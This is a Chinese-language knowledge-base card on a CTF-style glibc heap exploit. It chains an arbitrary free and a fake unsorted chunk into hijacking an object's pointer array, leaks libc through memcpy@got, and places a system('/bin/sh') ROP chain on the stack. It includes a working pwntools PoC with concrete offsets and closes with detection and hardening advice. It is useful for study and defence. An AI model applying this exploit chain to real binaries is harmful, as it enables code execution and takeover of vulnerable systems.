---
id: binary-pwn-heap-arbitrary-free-unsorted-carve-pointer-array-arb-rw
title: 任意 free 大缓冲后伪造 unsorted chunk 再切出 0x50 对象：覆盖 realloc 扩容块中的目标指针数组，把 edit/show 变成任意写与任意读
type: scenario
domain: binary
path: binary/pwn/heap
technique: arbitrary-free-unsorted-fake-chunk-carve-pointer-array-arb-rw
tags:
- pwn
- heap
- unsorted-bin
- fake-chunk
- arbitrary-free
- pointer-array
- arbitrary-read-write
- got-leak
- rop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1124
  verified_at: '2026-12-13T06:27:56+08:00'
  notes: 已对照原文与图06-08核对：图06 edit 末尾 free_0、my_read 0x50(任意free与目标指针数组)；图07 unsorted bin 伪造块；图08 大块0x2011与栈指针表；exp/正文的偏移0x20 free目标与0x28伪造size(0x1fe1)、切0x50、改stack-0x50/memcpy@got、show泄libc、edit写栈ROP均一致。已修正卡内把伪造过程描述为free后再edit的两步叙述，改为一次edit内同写free目标与伪造size、由edit末尾free入bin(与exp一致)。无比赛名/题目名，未设版本。
url: /docs/binary/pwn/heap/binary-pwn-heap-arbitrary-free-unsorted-carve-pointer-array-arb-rw/
draft: false
kb_aliases:
- 任意 free 伪造 unsorted chunk
- 0x50 对象数组任意读写
- realloc 扩容块指针数组覆写
- edit/show 目标指针劫持
- unsorted 切块控制对象
- memcpy GOT 泄露栈 ROP
---

## 一句话结论

菜单程序的 edit 会从对象内部的指针数组取复制目标、并存在一次“按输入偏移 0x20 处指针执行 free”的任意释放：在一次 edit 的内容里同时于偏移 0x20 写 free 目标、0x28 写伪造的 `0x1fe1` chunk size，让 edit 末尾的 free 把大缓冲以约 0x1fe0 的 unsorted chunk 放进 bin，反复 add 从该 unsorted chunk 切出 0x50 对象，覆盖这些对象里保存的目标指针（如 `stack-0x50` 与 `memcpy@got`），即可把 edit 变成任意地址写、show 变成任意地址读（泄 libc），最后向栈上写入 ROP 拿 shell。

## 原理

- **任意 free**：edit 输入的偏移 0x20 处存放的指针会在本次 edit 结束时被 `free`（原文实测 edit 最后存在任意地址 free，输入 0x50 字节时该处即 free 目标），因此可以释放任意可写堆块，包括 edit 自己使用的大缓冲。
- **大缓冲伪造 unsorted chunk**：edit 会把输入读入约 0x2010 字节的大缓冲；在同一次 edit 的内容里，偏移 0x20 写 free 目标（`heapbase+0xaa0+0x30`，落在大缓冲内部）、偏移 0x28 写 `0x1fe1`——free 目标对应 chunk（头在目标地址 -0x10，其 prev_size/size 恰好落在内容偏移 0x20/0x28）被伪造成约 0x1fe0 大小，edit 末尾的任意 free 便把这个大块作为可控 unsorted chunk 放进 bin（调试器中可见该伪造块）。
- **0x50 对象与目标指针数组**：add 出来的对象在反复 add 时会用 realloc 把某个堆块扩容到 0x50，这个 0x50 块里存放着多个“edit 内容要复制到的目标地址”指针（调试器中可见这些指针指向栈/堆上的实际缓冲区）。edit(id, buf, 0x50) 正是从对象里取这类指针作为 `my_read` 的写入目标，show 则从同一类指针读取。
- **从 unsorted 切出并覆写**：伪造 unsorted chunk 后连续 add，新的 0x50 对象直接从该 unsorted chunk 中切割获得，落在攻击者可写的大块范围内；再用 edit 写入 0x30 字节填充 + `p64(stack-0x50)`、`p64(memcpy@got)` 覆盖数组中的第 0、1 个指针。
- **任意读写成立**：此后 `edit(0, payload)` 会把 payload 复制到 stack-0x50（任意写，用于布置 ROP），`show(1)` 会从 `memcpy@got` 读出 libc 地址（任意读，减去 libc 中 memcpy 偏移得 libc 基址）；再用同一任意写把 `pop rdi;/bin/sh/ret;system` 链写到栈上覆盖返回路径，进程返回时执行 ROP。
- **边界**：依赖 free 目标可控、edit 的复制目标来自可覆盖的对象指针数组；glibc 版本需允许从 unsorted bin 按 0x50 请求切块（tcache 命中时需先填满对应 tcache）；伪造 chunk 的 size/链表字段需满足 glibc 校验；原文未复跑，具体偏移按题目布局调整，置信度按中等处理。

## 触发条件

- 菜单程序提供 add/show/edit，edit 长度限制约 0x50，但其写入目标指针来自堆上对象内部数组。
- edit 的输入内容可影响一次 free 的目标地址（可控偏移处存放指针并被执行 free）。
- 能泄露 PIE/heap/stack 地址（原文 add 后 show 直接泄露栈上数据）；大缓冲可被任意 free 释放，且其内容能预写伪造 chunk 的 size 字段。
- 目标 GOT 可读（Partial RELRO）或已有其它 libc 泄露点；栈地址已知可写入。

## 利用步骤

1. add 后 show，按对象内存布局解析出 PIE、heap、stack 地址（原文分别从数组第 40、8、32 字节处取 8 字节指针并减去固定偏移）。
2. 用一次 edit 在内容偏移 0x20 处放入要 free 的大缓冲内地址、偏移 0x28 处写入 `0x1fe1` 伪造该目标 chunk 的 size；edit 末尾的任意 free 使 unsorted bin 中出现可控大 chunk（调试器核对）。
3. 连续 add 数次，使新的 0x50 对象从该 unsorted chunk 切出；用 edit 覆盖对象数组：第 0 项写 `stack-0x50`，第 1 项写 `memcpy@got`。
4. `show(1)` 从 `memcpy@got` 读出 libc 指针，计算 libc 基址与 `pop rdi`/`system`/`/bin/sh` 地址。
5. `edit(0, payload)` 把 ROP 链写到 `stack-0x50`（覆盖保存返回地址/返回路径），触发返回即执行 `system("/bin/sh")`。

## PoC

按原文 exp 整理的关键片段（偏移以目标布局为准，未复跑）：

```python
# 1) 泄露 PIE/heap/stack（show 返回的对象数组按字节解析）
data_list = ast.literal_eval(p.recvline().decode())
pie       = u64(bytes(data_list[40:48])) - 0x0635B0
stack     = u64(bytes(data_list[32:40]))
heapbase  = u64(bytes(data_list[8:16]))  - 0x002ab0

# 2) 任意 free + 伪造 unsorted chunk 头
edit(0, b"a"*0x20 + p64(heapbase + 0xaa0 + 0x30) + p64(0x1fe1))

# 3) 从 unsorted 切出 0x50 对象并覆写目标指针数组
for _ in range(4): add()
memcpy_got = pie + 0x61DF8
edit(0, b"\x00"*0x30 + p64(stack - 0x50) + p64(memcpy_got))

# 4) show 任意读 memcpy@got 泄 libc
show(1)
libcbase = u64(bytes(data_list2[0:8])) - 0x1988c0

# 5) edit 任意写栈上 ROP
payload = p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)
edit(0, payload)
p.interactive()
```

## 变体与关联

- 与 [[binary-pwn-heap-realloc-expand-unlink-overlap-arbitrary-alloc]] 的区别：后者利用 `_int_realloc` 的 unlink 造 overlap；本卡是“任意 free + 大块内伪造 unsorted chunk + 从 unsorted 切出 0x50 对象”，再用对象指针数组完成任意读写。
- 与 [[binary-pwn-heap-fake-unsorted-chunk-prev-inuse-merge-bypass]]、[[binary-pwn-heap-unsorted-bin-attack-arbitrary-address-write]] 的伪造/攻击点不同：本卡不依赖 unlink 合并或 `bk` 攻击，而是让 unsorted 切割直接产出可覆盖的对象。
- 类似“全局/对象指针数组劫持”思路：[[binary-pwn-heap-bss-name-fake-chunk-unsorted-leak-malloc-hook]]、[[binary-pwn-heap-uaf-unsorted-bin-libc-leak]]。
- 边界：tcache 对 0x50 的截留、glibc 对 fake chunk size 的校验、free 目标可控性与栈地址泄露都是前提；布局随题目变化需重新调试。

## 检测与防御

- **检测**：对象内部“目标指针数组”所在块被大块 unsorted 切割覆盖、`memcpy@got` 等 GOT 项被 show 读取、随后栈上出现 ROP 链；heap 状态中 unsorted bin 含攻击者可控的伪造 chunk 头。
- **修复**：delete/edit 后清空指针并校验索引；不要把“写入目标/读取来源”这类指针放在可被堆溢出覆盖的对象里；edit 长度必须按实际块大小校验。
- **加固**：GOT 完整 RELRO 可阻断 GOT 读；PIE/ASLR 与堆基址隐藏提高门槛；对 unsorted bin 与 fake chunk 的完整性检查（glibc 新版本已有部分校验）。
